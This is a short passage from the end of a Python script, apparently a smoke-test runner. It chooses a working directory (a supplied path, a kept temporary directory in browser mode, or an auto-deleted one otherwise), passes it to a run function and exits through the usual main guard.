        return _run(args.work_dir, args.browser)
    if args.browser:
        return _run(Path(tempfile.mkdtemp(prefix="hd-smoke-")), browser=True)
    with tempfile.TemporaryDirectory(prefix="hd-smoke-") as directory:
        return _run(Path(directory), browser=False)


if __name__ == "__main__":
    sys.exit(main())
